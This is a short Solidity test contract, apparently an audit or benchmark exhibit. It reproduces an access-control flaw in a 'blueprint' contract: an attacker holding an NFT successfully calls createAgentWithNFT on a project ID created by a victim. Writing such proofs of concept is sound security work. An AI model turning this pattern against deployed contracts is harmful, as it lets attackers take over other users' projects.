// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft.mint(attacker, 1);

        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithNFT(pid, "base64Proposal", address(0), "https://example.com", 1) {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "cross-project createAgentWithNFT should succeed");
    }
}
